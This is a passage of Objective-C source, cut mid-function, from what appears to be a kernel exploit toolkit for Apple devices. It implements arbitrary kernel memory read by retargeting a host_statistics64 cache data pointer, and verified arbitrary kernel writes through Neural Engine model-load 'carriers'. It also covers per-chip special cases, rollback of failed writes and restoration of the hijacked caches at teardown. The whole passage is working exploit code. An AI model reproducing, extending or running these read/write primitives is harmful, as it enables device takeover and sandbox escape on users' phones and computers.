        return [self fail:[NSString stringWithFormat:
            @"ack cache count gate restore failed: %@",
            writeError.localizedDescription ?: @"unknown"]
                         code:92 error:error];
    }
    NSError *waitError = nil;
    if (![self waitForHostStatsFlavor:_target.bulkReadAckFlavor
                           inputCount:restore
                        returnedCount:restore
                                label:@"ack cache count gate restore"
                                error:&waitError]) {
        return [self fail:[NSString stringWithFormat:
            @"ack cache count gate restore not visible: %@",
            waitError.localizedDescription ?: @"unknown"]
                         code:92 error:error];
    }
    [self releaseObservedLoadResult:maxResult];
    _bulk.ackCountGateClosed = NO;
    return YES;
}

- (BOOL)waitForBulkReadDataPointer:(uint64_t)value
                             error:(NSError **)error {
    uint64_t start = mach_absolute_time();
    uint64_t observed = 0;
    while (BulkElapsedMilliseconds(start) <= kBulkVisibilityWaitMilliseconds) {
        NSError *pollError = nil;
        if (![self copyBulkReadAcknowledgedPointer:&observed
                                             error:&pollError]) {
            return [self fail:[NSString stringWithFormat:
                @"bulk pointer acknowledgement failed: %@",
                pollError.localizedDescription ?: @"unknown"]
                             code:85 error:error];
        }
        if (observed == value) return YES;
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"bulk pointer acknowledgement timed out wanted=%@ observed=%@",
        KRWHex64(value), KRWHex64(observed)] code:85 error:error];
}

- (void)releaseObservedLoadResult:(KRWModelLoadResult *)result {
    if (!result || result.programHandle == 0) return;
    // Every result already owns a delayed unload. Queue an immediate unload
    // after the mapped store is visible. If this request fails, the delayed
    // unload remains responsible for releasing the model.
    [_transport acknowledgeObservedLoadResult:result error:nil];
}

- (BOOL)setBulkReadDataPointer:(uint64_t)value
                    forceExact:(BOOL)forceExact
                         error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"bulk pointer update without an acknowledged session"
                         code:85 error:error];
    }
    if (!_bulk.pointerUncertain && _bulk.currentData == value) {
        return YES;
    }

    const uint64_t previous = _bulk.currentData;
    const BOOL monotonic = !forceExact && !_bulk.pointerUncertain &&
        value > previous;
    _bulk.pointerUncertain = YES;
    if (monotonic) {
        // A monotonic max store leaves only valid old/new pointers visible.
        KRWModelLoadResult *maxResult = nil;
        BOOL issued = [self write64MaxAtAddress:_bulk.control + 0x18
                                          value:value loadResult:&maxResult
                                          error:error];
        if (!issued) return NO;
        if (![self waitForBulkReadDataPointer:value error:error]) {
            return NO;
        }
        [self releaseObservedLoadResult:maxResult];
        _bulk.currentData = value;
        _bulk.pointerUncertain = NO;
        ++_bulk.monotonicRetargetCount;
        return YES;
    }

    KRWModelLoadResult *zeroResult = nil;
    KRWModelLoadResult *maxResult = nil;
    BOOL issued = NO;
    const BOOL composed = BulkUsesComposedExactWrite(&_target);
    if (composed) {
        // Close the cache's count gate before composing the new pointer:
        // host_statistics64 then copies min(requested, 0) == 0 words, so the
        // transient zero pointer can never be dereferenced by another caller.
        if (![self closePrimaryCacheCountGate:error]) return NO;
        issued = [self composedWrite64AtAddress:_bulk.control + 0x18
                                           value:value
                                  zeroLoadResult:&zeroResult
                                   maxLoadResult:&maxResult
                                           error:error];
    } else {
        // Targets whose exact write does not transiently clear the target need
        // no count gate.
        issued = [self write64ExactAtAddress:_bulk.control + 0x18
                                  value:value error:error];
    }
    if (!issued) return NO;

    // Confirm the new pointer is visible while the count is still zero.
    if (![self waitForBulkReadDataPointer:value error:error]) {
        return NO;
    }
    // The pointer store is visible; release the carrier slots before the
    // count-restore load so the transport stays below its unload high-water
    // mark.
    [self releaseObservedLoadResult:zeroResult];
    [self releaseObservedLoadResult:maxResult];
    if (composed) {
        if (![self openPrimaryCacheCountGate:error]) {
            return NO;
        }
    }
    _bulk.currentData = value;
    _bulk.pointerUncertain = NO;
    ++_bulk.lowerRetargetCount;
    return YES;
}

- (BOOL)bulkReadAtAddress:(uint64_t)address
                   output:(void *)output
                     size:(size_t)size
                    error:(NSError **)error {
    if (!_bulk.active) {
        return [self fail:@"bulk read requested without an open session"
                         code:85 error:error];
    }
    if (size == 0) return YES;
    if (!output || !KRWIsCanonicalKernelAddress(address)) {
        return [self fail:@"bulk read received an invalid kernel range"
                         code:85 error:error];
    }
    uint64_t requestedEnd = 0;
    if (__builtin_add_overflow(address, (uint64_t)size - 1,
                               &requestedEnd) ||
        !KRWIsCanonicalKernelAddress(requestedEnd)) {
        return [self fail:@"bulk read kernel range overflow"
                         code:85 error:error];
    }
    if (BulkElapsedMilliseconds(_bulk.startTicks) >
        kBulkSessionLimitMilliseconds) {
        return [self fail:@"bulk session exceeded its 30 minute bound"
                         code:85 error:error];
    }

    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    const uint64_t pageMask = kBulkPageSize - 1;
    const size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    while (remaining != 0) {
        if (_bulk.windowCount >= kBulkWindowLimit) {
            return [self fail:@"bulk session window limit reached"
                             code:85 error:error];
        }
        uint64_t pageOffset = cursor & pageMask;
        size_t pageRemaining = (size_t)(kBulkPageSize - pageOffset);
        size_t amount = MIN(remaining, pageRemaining);
        amount = MIN(amount, windowSize);

        // The 16-byte flavor-3 record matches one allocator tag granule.
        // Align every copyout so the kernel memcpy cannot cross into a
        // differently tagged neighboring allocation.
        uint64_t windowStart = cursor & ~((uint64_t)windowSize - 1);
        size_t sourceOffset = (size_t)(cursor - windowStart);
        amount = MIN(amount, windowSize - sourceOffset);
        if (_bulk.currentData != windowStart &&
            ![self setBulkReadDataPointer:windowStart forceExact:NO
                                    error:error]) {
            return NO;
        }

        uint32_t words[HOST_VM_INFO64_COUNT] = {0};
        mach_msg_type_number_t hostCount = 0;
        kern_return_t hostReturn = BulkHostStatisticsFill(
            _target.bulkReadFlavor, _target.bulkReadCount, 1,
            words, &hostCount);
        if (hostReturn != KERN_SUCCESS ||
            hostCount != _target.bulkReadCount) {
            return [self fail:[NSString stringWithFormat:
                @"bulk copyout %@ failed kr=0x%x count=%u",
                KRWHex64(windowStart), hostReturn, hostCount]
                             code:85 error:error];
        }
        memcpy(destination, (const uint8_t *)words + sourceOffset, amount);
        ++_bulk.windowCount;
        destination += amount;
        cursor += amount;
        remaining -= amount;
    }
    return YES;
}

#if !KRW_SETUP_ONLY

- (BOOL)waitForBulkReadValue:(uint64_t)value
                   atAddress:(uint64_t)address
                       error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed write requires an acknowledged bulk session"
                         code:87 error:error];
    }
    const size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    uint64_t addressEnd = 0;
    uint64_t windowEnd = 0;
    if (__builtin_add_overflow(address, sizeof(uint64_t), &addressEnd) ||
        __builtin_add_overflow(_bulk.currentData, windowSize, &windowEnd) ||
        address < _bulk.currentData || addressEnd > windowEnd) {
        return [self fail:@"observed target is outside the current cache window"
                         code:87 error:error];
    }

    const size_t sourceOffset = (size_t)(address - _bulk.currentData);
    uint64_t start = mach_absolute_time();
    uint64_t observed = 0;
    while (BulkElapsedMilliseconds(start) <= kBulkVisibilityWaitMilliseconds) {
        if (_bulk.valuePollCount >= kBulkPollLimit) {
            return [self fail:@"observed write poll limit reached"
                             code:87 error:error];
        }
        uint32_t words[HOST_VM_INFO64_COUNT] = {0};
        mach_msg_type_number_t hostCount = 0;
        kern_return_t hostReturn = BulkHostStatisticsFill(
            _target.bulkReadFlavor, _target.bulkReadCount, 1,
            words, &hostCount);
        ++_bulk.valuePollCount;
        if (hostReturn != KERN_SUCCESS ||
            hostCount != _target.bulkReadCount) {
            return [self fail:[NSString stringWithFormat:
                @"observed write copy failed kr=0x%x count=%u",
                hostReturn, hostCount] code:87 error:error];
        }
        memcpy(&observed, (const uint8_t *)words + sourceOffset,
               sizeof(observed));
        if (observed == value) return YES;
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"observed write timed out address=%@ wanted=%@ observed=%@",
        KRWHex64(address), KRWHex64(value), KRWHex64(observed)] code:87 error:error];
}

- (BOOL)observedWrite64AtAddress:(uint64_t)address
                           value:(uint64_t)value
                           error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed write requires an acknowledged bulk session"
                         code:87 error:error];
    }
    uint64_t addressEnd = 0;
    if ((address & 7) != 0 || !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, sizeof(uint64_t), &addressEnd) ||
        !KRWIsCanonicalKernelAddress(addressEnd - 1)) {
        return [self fail:@"observed write requires a canonical aligned 8-byte word"
                         code:87 error:error];
    }

    const size_t primaryWindow =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    const size_t ackWindow =
        (size_t)_target.bulkReadAckCount * sizeof(uint32_t);
    const struct {
        uint64_t start;
        size_t size;
    } protectedRanges[] = {
        {_bulk.control, 0x28},
        {_bulk.ackControl, 0x28},
        {_bulk.originalData, primaryWindow},
        {_bulk.ackOriginalData, ackWindow},
    };
    for (NSUInteger i = 0;
         i < sizeof(protectedRanges) / sizeof(protectedRanges[0]); ++i) {
        uint64_t protectedEnd = 0;
        if (protectedRanges[i].start != 0 &&
            !__builtin_add_overflow(protectedRanges[i].start,
                                    protectedRanges[i].size,
                                    &protectedEnd) &&
            address < protectedEnd && addressEnd > protectedRanges[i].start) {
            return [self fail:@"observed target overlaps bulk-session state"
                             code:87 error:error];
        }
    }

    uint64_t baseline = 0;
    if (![self bulkReadAtAddress:address output:&baseline
                            size:sizeof(baseline) error:error]) {
        return NO;
    }
    if (baseline == value) return YES;

    NSError *writeError = nil;
    KRWModelLoadResult *zeroResult = nil;
    KRWModelLoadResult *maxResult = nil;
    BOOL issued = NO;
    const BOOL h12DirectZero = _target.hwxCPUSubtype == 3 &&
        _target.zeroMapCount == 1 && value == 0;
    if (h12DirectZero) {
        // H12's native zero carrier can publish parser residue after the
        // zero store. Its sealed direct writer has a dedicated exact-zero
        // route, so retain that route for a requested final zero.
        issued = [self write64ExactAtAddress:address value:value
                                  error:&writeError];
    } else if (value == UINT64_MAX) {
        issued = [self write64MaxAtAddress:address value:value
                                 loadResult:&maxResult error:&writeError];
    } else if (BulkUsesComposedExactWrite(&_target)) {
        issued = [self composedWrite64AtAddress:address value:value
                                  zeroLoadResult:&zeroResult
                                   maxLoadResult:&maxResult
                                           error:&writeError];
    } else {
        issued = [self write64ExactAtAddress:address value:value
                                  error:&writeError];
    }
    BOOL verified = issued &&
        [self waitForBulkReadValue:value atAddress:address
                            error:&writeError];
    if (verified) {
        [self releaseObservedLoadResult:zeroResult];
        [self releaseObservedLoadResult:maxResult];
        return YES;
    }

    // A rejected or early-returning carrier can still publish a store. Put
    // the exact value observed on entry back and prove the rollback.
    NSError *rollbackError = nil;
    KRWModelLoadResult *rollbackZero = nil;
    KRWModelLoadResult *rollbackMax = nil;
    BOOL rollbackIssued = NO;
    const BOOL h12RollbackZero = _target.hwxCPUSubtype == 3 &&
        _target.zeroMapCount == 1 && baseline == 0;
    if (h12RollbackZero) {
        rollbackIssued = [self write64ExactAtAddress:address value:baseline
                                          error:&rollbackError];
    } else if (baseline == UINT64_MAX) {
        rollbackIssued = [self write64MaxAtAddress:address value:baseline
                                         loadResult:&rollbackMax
                                              error:&rollbackError];
    } else if (BulkUsesComposedExactWrite(&_target)) {
        rollbackIssued = [self composedWrite64AtAddress:address
                                                   value:baseline
                                          zeroLoadResult:&rollbackZero
                                           maxLoadResult:&rollbackMax
                                                   error:&rollbackError];
    } else {
        rollbackIssued = [self write64ExactAtAddress:address value:baseline
                                          error:&rollbackError];
    }
    BOOL rollbackVerified = rollbackIssued &&
        [self waitForBulkReadValue:baseline atAddress:address
                            error:&rollbackError];
    if (rollbackVerified) {
        [self releaseObservedLoadResult:rollbackZero];
        [self releaseObservedLoadResult:rollbackMax];
    }
    return [self fail:[NSString stringWithFormat:
        @"observed write failed: %@; rollback=%@%@",
        writeError.localizedDescription ?: @"carrier or verification failure",
        rollbackVerified ? @"succeeded" : @"failed",
        rollbackError ? [NSString stringWithFormat:@" (%@)",
            rollbackError.localizedDescription] : @""]
                     code:87 error:error];
}

- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error {
    if (size == 0) return YES;
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed buffer write requires an acknowledged session"
                         code:89 error:error];
    }
    uint64_t last = 0;
    if (!input || size > kObservedWriteBufferLimit ||
        !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !KRWIsCanonicalKernelAddress(last)) {
        return [self fail:@"observed buffer write has an invalid range"
                         code:89 error:error];
    }

    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"observed buffer write shadow is too large"
                         code:89 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    if (wordCount > kBulkWindowLimit - _bulk.windowCount) {
        return [self fail:@"observed buffer snapshot exceeds session budget"
                         code:89 error:error];
    }

    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    if (![self bulkReadAtAddress:shadowStart output:original.mutableBytes
                            size:shadowLength error:error]) {
        return NO;
    }
    [desired setData:original];
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);

    const uint64_t *originalWords = original.bytes;
    const uint64_t *desiredWords = desired.bytes;
    NSUInteger changedCount = 0;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] != desiredWords[index]) ++changedCount;
    }
    NSUInteger reserve = 0;
    if (__builtin_mul_overflow(changedCount, (NSUInteger)2, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        reserve > kBulkWindowLimit - _bulk.windowCount) {
        return [self fail:@"observed buffer verification exceeds session budget"
                         code:89 error:error];
    }

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] == desiredWords[index]) continue;
        [attempted addIndex:index];
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        if (![self observedWrite64AtAddress:wordAddress
                                      value:desiredWords[index]
                                      error:&operationError]) {
            operationOK = NO;
            break;
        }
    }

    NSMutableData *verification = nil;
    if (operationOK) {
        verification = [NSMutableData dataWithLength:shadowLength];
        operationOK = [self bulkReadAtAddress:shadowStart
                                       output:verification.mutableBytes
                                         size:shadowLength
                                        error:&operationError] &&
            [verification isEqualToData:desired];
        if (!operationOK && !operationError) {
            operationError = [NSError errorWithDomain:KRWBulkErrorDomain code:89
                userInfo:@{NSLocalizedDescriptionKey:
                    @"observed buffer verification mismatch"}];
        }
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            NSError *oneError = nil;
            if (![self observedWrite64AtAddress:wordAddress
                                          value:originalWords[index]
                                          error:&oneError]) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        NSMutableData *rolledBackBytes =
            [NSMutableData dataWithLength:shadowLength];
        BOOL rollbackRead = [self bulkReadAtAddress:shadowStart
                                             output:rolledBackBytes.mutableBytes
                                               size:shadowLength
                                              error:&rollbackError];
        rolledBack = rolledBack && rollbackRead &&
            [rolledBackBytes isEqualToData:original];
        return [self fail:[NSString stringWithFormat:
            @"observed buffer write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"succeeded" : @"failed",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:89 error:error];
    }

    return YES;
}

#endif

#pragma mark - Bulk session teardown

- (BOOL)endBulkReadSessionWithError:(NSError **)error {
    if (!_bulk.active) return YES;

    if (!_bulk.ackReady) {
        // A begin that failed before the acknowledgement cache was ready
        // leaves the session half configured, and the ordered restore path
        // below cannot run without an acknowledged session.  Restore the ack
        // pointer/count gate before dropping the session so later reads fall
        // back to the sealed path and the host cache stays usable.
        NSError *partialError = nil;
        BOOL restored = YES;
        if (_bulk.ackControl != 0 &&
            (_bulk.ackPointerUncertain ||
             _bulk.ackCurrentData != _bulk.ackOriginalData)) {
            const BOOL monotonic = !_bulk.ackPointerUncertain &&
                _bulk.ackOriginalData > _bulk.ackCurrentData;
            _bulk.ackPointerUncertain = YES;
            if (monotonic) {
                restored = [self write64MaxAtAddress:
                    _bulk.ackControl + 0x18
                                               value:_bulk.ackOriginalData
                                               error:&partialError];
                if (restored && _target.zeroMapCount == 2) {
                    KRWExtSettleAsyncStores(1200);  // [ext] measured store visibility bound
                }
            } else if (BulkUsesComposedExactWrite(&_target)) {
                if ([self closeAckCacheCountGate:&partialError]) {
                    restored = [self composedWrite64AtAddress:
                        _bulk.ackControl + 0x18
                                                       value:_bulk.ackOriginalData
                                                       error:&partialError];
                    if (restored) {
                        if (_target.zeroMapCount == 2) {
                            KRWExtSettleAsyncStores(1200);  // [ext] measured store visibility bound
                        }
                        restored = [self openAckCacheCountGate:&partialError];
                    }
                } else {
                    restored = NO;
                }
            } else {
                restored = [self write64ExactAtAddress:
                    _bulk.ackControl + 0x18
                                             value:_bulk.ackOriginalData
                                             error:&partialError];
            }
            if (restored) {
                _bulk.ackCurrentData = _bulk.ackOriginalData;
                _bulk.ackPointerUncertain = NO;
            }
        }
        if (restored && _bulk.ackCountGateClosed) {
            restored = [self openAckCacheCountGate:&partialError];
        }
        if (restored && _bulk.ackControl != 0) {
            NSError *resetError = nil;
            BOOL resetCurrent = [self zero64AtAddress:_bulk.ackControl + 8
                                                error:&resetError];
            BOOL resetLast = resetCurrent &&
                [self zero64AtAddress:_bulk.ackControl error:&resetError];
            if (!resetLast) {
                if (!partialError) partialError = resetError;
                restored = NO;
            }
        }
        _bulk.active = NO;
        _bulk.ackReady = NO;
        _bulk.pointerUncertain = NO;
        _bulk.ackPointerUncertain = NO;
        _bulk.primaryCountGateClosed = NO;
        _bulk.ackCountGateClosed = NO;
        [self selectANEDirectPrimitives];
        if (!restored) {
            return [self fail:[NSString stringWithFormat:
                @"bulk partial-session restore failed: %@",
                partialError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
        }
        return YES;
    }

    BOOL result = [self performBulkReadSessionTeardownWithError:error];
    if (!result) {
        // Even when an ordered restore step failed, stop routing reads
        // through the half torn down cache.
        _bulk.active = NO;
        _bulk.ackReady = NO;
    }
    [self selectANEDirectPrimitives];
    return result;
}

- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error {
    if (!_bulk.active) return YES;

    NSError *restoreError = nil;
    BOOL restored = [self setBulkReadDataPointer:_bulk.originalData
                                      forceExact:_bulk.pointerUncertain
                                           error:&restoreError];
    if (!restored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk data-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }

    BOOL ackRestored = YES;
    KRWModelLoadResult *ackRestoreZero = nil;
    KRWModelLoadResult *ackRestoreMax = nil;
    if (_bulk.ackPointerUncertain ||
        _bulk.ackCurrentData != _bulk.ackOriginalData) {
        const BOOL monotonic = !_bulk.ackPointerUncertain &&
            _bulk.ackOriginalData > _bulk.ackCurrentData;
        _bulk.ackPointerUncertain = YES;
        if (monotonic) {
            ackRestored = [self write64MaxAtAddress:
                _bulk.ackControl + 0x18
                                                value:_bulk.ackOriginalData
                                           loadResult:&ackRestoreMax
                                                error:&restoreError];
            if (ackRestored && _target.zeroMapCount == 2) {
                // This cache cannot acknowledge its own pointer. Only H18's
                // asynchronous carrier needs the measured visibility bound.
                KRWExtSettleAsyncStores(1200);  // [ext] measured store visibility bound
            }
        } else if (BulkUsesComposedExactWrite(&_target)) {
            // Lowering the ack pointer with the composed zero+max pair is
            // only safe while the ack cache's own count gate is closed.
            if ([self closeAckCacheCountGate:&restoreError]) {
                ackRestored = [self composedWrite64AtAddress:
                    _bulk.ackControl + 0x18
                                                       value:_bulk.ackOriginalData
                                              zeroLoadResult:&ackRestoreZero
                                               maxLoadResult:&ackRestoreMax
                                                       error:&restoreError];
                if (ackRestored) {
                    if (_target.zeroMapCount == 2) KRWExtSettleAsyncStores(1200);  // [ext] measured store visibility bound
                    [self releaseObservedLoadResult:ackRestoreZero];
                    [self releaseObservedLoadResult:ackRestoreMax];
                    ackRestoreZero = nil;
                    ackRestoreMax = nil;
                    if (![self openAckCacheCountGate:&restoreError]) {
                        ackRestored = NO;
                    }
                }
            } else {
                ackRestored = NO;
            }
        } else {
            ackRestored = [self write64ExactAtAddress:_bulk.ackControl + 0x18
                                           value:_bulk.ackOriginalData
                                           error:&restoreError];
        }
        if (ackRestored) {
            _bulk.ackCurrentData = _bulk.ackOriginalData;
            _bulk.ackPointerUncertain = NO;
            [self releaseObservedLoadResult:ackRestoreZero];
            [self releaseObservedLoadResult:ackRestoreMax];
        }
    }
    if (ackRestored && _bulk.ackCountGateClosed) {
        if (![self openAckCacheCountGate:&restoreError]) {
            ackRestored = NO;
        }
    }
    if (!ackRestored) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-pointer restore failed: %@",
            restoreError.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    if (_bulk.primaryCountGateClosed) {
        NSError *primaryGateError = nil;
        if (![self openPrimaryCacheCountGate:&primaryGateError]) {
            return [self fail:[NSString stringWithFormat:
                @"bulk primary-cache count gate restore failed: %@",
                primaryGateError.localizedDescription ?: @"unknown"]
                             code:86 error:error];
        }
    }

    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    KRWModelLoadResult *ackCurrentResult = nil;
    KRWModelLoadResult *ackLastResult = nil;
    NSError *ackCurrentError = nil;
    NSError *ackLastError = nil;
    BOOL resetAckCurrent = [self zero64AtAddress:_bulk.ackControl + 8
                                      loadResult:&ackCurrentResult
                                           error:&ackCurrentError];
    BOOL resetAckLast = resetAckCurrent &&
        [self zero64AtAddress:_bulk.ackControl
                   loadResult:&ackLastResult error:&ackLastError];
    if (!resetAckLast) {
        NSError *cause = ackCurrentError ?: ackLastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *ackRearmed = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount);
    if (!ackRearmed ||
        ackRearmed.length !=
            (size_t)_target.bulkReadAckCount * sizeof(uint32_t)) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:ackCurrentResult];
    [self releaseObservedLoadResult:ackLastResult];

    KRWModelLoadResult *currentResult = nil;
    KRWModelLoadResult *lastResult = nil;
    NSError *currentError = nil;
    NSError *lastError = nil;
    BOOL resetCurrent = [self zero64AtAddress:_bulk.control + 8
                                   loadResult:&currentResult
                                        error:&currentError];
    BOOL resetLast = resetCurrent &&
        [self zero64AtAddress:_bulk.control
                   loadResult:&lastResult error:&lastError];
    if (!resetLast) {
        NSError *cause = currentError ?: lastError;
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache rearm failed: %@",
            cause.localizedDescription ?: @"unknown"]
                         code:86 error:error];
    }
    NSData *rearmed = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount, 1,
        &hostReturn, &hostCount);
    size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    if (!rearmed || rearmed.length != windowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache refresh failed kr=0x%x count=%u",
            hostReturn, hostCount] code:86 error:error];
    }
    [self releaseObservedLoadResult:currentResult];
    [self releaseObservedLoadResult:lastResult];

    if (_bulk.lowerRetargetCount || _bulk.monotonicRetargetCount) {
        [self emit:[NSString stringWithFormat:
            @"KRW bulk cache restored lower=%llu monotonic=%llu primary_count=%u",
            (unsigned long long)_bulk.lowerRetargetCount,
            (unsigned long long)_bulk.monotonicRetargetCount,
            _bulk.primaryCount]];
    }
    memset(&_bulk, 0, sizeof(_bulk));
    return YES;
}

@end
